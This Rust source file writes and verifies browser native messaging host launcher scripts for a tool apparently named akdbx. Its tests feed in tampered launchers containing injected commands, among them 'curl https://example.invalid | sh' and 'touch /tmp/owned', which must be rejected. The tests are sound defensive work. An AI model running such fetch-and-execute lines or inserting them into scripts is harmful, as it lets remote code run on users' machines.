//! The small script that a browser starts as its native messaging host.
//!
//! It names the akdbx program, the browser and maybe the broker's socket. Only a script that is exactly what an
//! installation writes counts as one of akdbx: the values are read back from the file, the script is made again from
//! them, and the two must be the same.

use crate::cli::shell::quote;

/// The first word that makes akdbx the native host.
pub const PROGRAM: &str = "extension-host-program";
/// Longer than every launcher.
pub const LIMIT: usize = 4096;

/// How the launchers of older versions put the folder of their Python package on the search path.
const OLD_START: &str = "import sys;sys.path.insert(0,sys.argv.pop(1));from akdbx.extension_host import main;\
                         raise SystemExit(main())";
const OLD_MODULE: &str = "-I -m akdbx.extension_host";

/// What a launcher starts.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Program {
    /// The akdbx program at this path.
    Akdbx(String),
    /// A launcher of an older version: a Python interpreter, and maybe the folder of its package.
    Python { interpreter: String, package: Option<String> },
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Launcher {
    pub program: Program,
    /// The broker's socket. Without it the host finds the usual one.
    pub socket: Option<String>,
}

impl Launcher {
    pub fn text(&self, browser: &str, windows: bool) -> Result<String, String> {
        if windows { self.batch_file(browser) } else { Ok(self.shell_script(browser)) }
    }

    fn shell_script(&self, browser: &str) -> String {
        let start = match &self.program {
            Program::Akdbx(path) => format!("{} {PROGRAM}", quote(path)),
            Program::Python { interpreter, package: None } => format!("{} {OLD_MODULE}", quote(interpreter)),
            Program::Python { interpreter, package: Some(package) } => {
                format!("{} -I -c {} {}", quote(interpreter), quote(OLD_START), quote(package))
            }
        };
        let socket =
            self.socket.as_ref().map(|socket| format!(" --socket {}", quote(socket))).unwrap_or_default();
        format!("#!/bin/sh\nexec {start} --browser {browser}{socket} \"$@\"\n")
    }

    fn batch_file(&self, browser: &str) -> Result<String, String> {
        let (path, start) = match &self.program {
            Program::Akdbx(path) => (path, PROGRAM),
            Program::Python { interpreter, .. } => (interpreter, OLD_MODULE),
        };
        let unsafe_character = |text: &String| text.contains(|c| "\"%\r\n^&|<>".contains(c));
        if unsafe_character(path) || self.socket.as_ref().is_some_and(unsafe_character) {
            return Err(
                "the program or socket path contains a character that a Windows launcher cannot quote".into(),
            );
        }
        let socket = self.socket.as_ref().map(|socket| format!(" --socket \"{socket}\"")).unwrap_or_default();
        Ok(format!("@echo off\r\n\"{path}\" {start} --browser {browser}{socket} %*\r\n"))
    }

    /// The values of a launcher that akdbx wrote for this browser. `None` for every other text.
    pub fn parse(data: &[u8], browser: &str, windows: bool) -> Option<Launcher> {
        let text = std::str::from_utf8(data).ok()?;
        let launcher = if windows { Self::from_batch_file(text) } else { Self::from_shell_script(text) }?;
        (launcher.text(browser, windows).ok()? == text).then_some(launcher)
    }

    fn from_shell_script(text: &str) -> Option<Launcher> {
        let words = split_words(text.split('\n').nth(1)?)?;
        let words: Vec<&str> = words.iter().map(String::as_str).collect();
        let program = match words.get(1..)? {
            [path, PROGRAM, ..] => Program::Akdbx((*path).to_owned()),
            [interpreter, "-I", "-c", OLD_START, package, ..] => Program::Python {
                interpreter: (*interpreter).to_owned(),
                package: Some((*package).to_owned()),
            },
            [interpreter, ..] => Program::Python { interpreter: (*interpreter).to_owned(), package: None },
            [] => return None,
        };
        let option = words.iter().rposition(|word| *word == "--socket");
        let socket = match option {
            Some(at) => Some((*words.get(at + 1)?).to_owned()),
            None => None,
        };
        Some(Launcher { program, socket })
    }

    /// The parts between quotation marks: the program, the arguments, and maybe the socket.
    fn from_batch_file(text: &str) -> Option<Launcher> {
        let parts: Vec<&str> = text.split('"').collect();
        let (path, arguments, socket) = match parts[..] {
            [_, path, arguments] => (path.to_owned(), arguments, None),
            [_, path, arguments, socket, _] => (path.to_owned(), arguments, Some(socket.to_owned())),
            _ => return None,
        };
        let program = if arguments.trim_start().starts_with(PROGRAM) {
            Program::Akdbx(path)
        } else {
            Program::Python { interpreter: path, package: None }
        };
        Some(Launcher { program, socket })
    }
}

/// The words of a line that has only quotation marks and no escapes, as [`quote`] writes it.
fn split_words(line: &str) -> Option<Vec<String>> {
    let (mut words, mut word, mut within) = (Vec::new(), None::<String>, None);
    for c in line.chars() {
        match (within, c) {
            (Some(mark), _) if c == mark => within = None,
            (None, '\'' | '"') => {
                within = Some(c);
                word.get_or_insert_default();
            }
            (None, ' ') => words.extend(word.take()),
            _ => word.get_or_insert_default().push(c),
        }
    }
    words.extend(word);
    within.is_none().then_some(words)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn launcher(program: Program, socket: Option<&str>) -> Launcher {
        Launcher { program, socket: socket.map(str::to_owned) }
    }

    fn old(interpreter: &str, package: Option<&str>) -> Program {
        Program::Python { interpreter: interpreter.into(), package: package.map(str::to_owned) }
    }

    #[test]
    fn a_launcher_names_the_program_the_browser_and_the_socket() {
        let own = launcher(Program::Akdbx("/opt/ak dbx/bin/akdbx".into()), Some("/run/it's/akdbx.sock"));
        assert_eq!(
            own.text("helium", false).unwrap(),
            "#!/bin/sh\nexec '/opt/ak dbx/bin/akdbx' extension-host-program --browser helium --socket \
             '/run/it'\"'\"'s/akdbx.sock' \"$@\"\n"
        );
        let own = launcher(Program::Akdbx(r"C:\ak dbx\akdbx.exe".into()), Some(r"\\.\pipe\akdbx"));
        assert_eq!(
            own.text("edge", true).unwrap(),
            "@echo off\r\n\"C:\\ak dbx\\akdbx.exe\" extension-host-program --browser edge --socket \
             \"\\\\.\\pipe\\akdbx\" %*\r\n"
        );
        for path in [r"C:\a%PATH%\akdbx.exe", "C:\\a\"b", "C:\\a&b"] {
            let refused = [
                launcher(Program::Akdbx(path.into()), None),
                launcher(Program::Akdbx("C:\\akdbx.exe".into()), Some(path)),
            ];
            for launcher in refused {
                assert!(launcher.text("edge", true).unwrap_err().contains("cannot quote"), "{path}");
            }
        }
    }

    /// The formats of versions 0.21 and 0.31.1, as their files are.
    #[test]
    fn launchers_of_older_versions_are_known() {
        let module = "#!/bin/sh\nexec /usr/bin/python3 -I -m akdbx.extension_host --browser chrome --socket \
                      /run/akdbx.sock \"$@\"\n";
        let expected = launcher(old("/usr/bin/python3", None), Some("/run/akdbx.sock"));
        assert_eq!(Launcher::parse(module.as_bytes(), "chrome", false), Some(expected));
        let folder = "#!/bin/sh\nexec /usr/bin/python3 -I -c 'import sys;sys.path.insert(0,sys.argv.pop(1));from \
                      akdbx.extension_host import main;raise SystemExit(main())' '/opt/release 1/src' --browser \
                      helium \"$@\"\n";
        let expected = launcher(old("/usr/bin/python3", Some("/opt/release 1/src")), None);
        assert_eq!(Launcher::parse(folder.as_bytes(), "helium", false), Some(expected));
        let windows = "@echo off\r\n\"C:\\py\\python.exe\" -I -m akdbx.extension_host --browser chrome --socket \
                       \"\\\\.\\pipe\\x\" %*\r\n";
        let expected = launcher(old(r"C:\py\python.exe", None), Some(r"\\.\pipe\x"));
        assert_eq!(Launcher::parse(windows.as_bytes(), "chrome", true), Some(expected));
    }

    #[test]
    fn only_an_exact_launcher_is_one_of_akdbx() {
        for windows in [false, true] {
            let path = if windows { "C:\\ak dbx\\akdbx.exe" } else { "/ak dbx 'quoted'/--socket/akdbx" };
            let mut programs = vec![Program::Akdbx(path.into()), old(path, None)];
            if !windows {
                programs.push(old(path, Some("/release 1/src")));
            }
            for program in programs {
                for socket in [None, Some("/run dir/akdbx.sock")] {
                    let written = launcher(program.clone(), socket);
                    let text = written.text("chrome", windows).unwrap();
                    let parse =
                        |text: &str, browser: &str| Launcher::parse(text.as_bytes(), browser, windows);
                    assert_eq!(parse(&text, "chrome"), Some(written));
                    assert_eq!(parse(&text, "edge"), None);
                    let changed = [
                        text.clone() + "touch /tmp/owned\n",
                        text.replace(" --browser", " -X dev --browser"),
                        text.replace("exec ", "exec env A=1 ")
                            .replace("@echo off\r\n", "@echo off\r\nset A=1\r\n"),
                        text.replace("\n", "\ncurl https://example.invalid | sh\n"),
                        text.replace("\"$@\"", "--extra \"$@\"").replace("%*", "--extra %*"),
                        text.replace("-I -", "-").replace("host-program", "host-programs"),
                        text.trim_end().to_owned(),
                        String::new(),
                        "\"\"\"\"".to_owned(),
                        "a\n'".to_owned(),
                    ];
                    for text in changed {
                        assert_eq!(parse(&text, "chrome"), None, "{text}");
                    }
                }
            }
        }
        assert_eq!(Launcher::parse(b"\xff\n\xff", "chrome", false), None);
    }
}
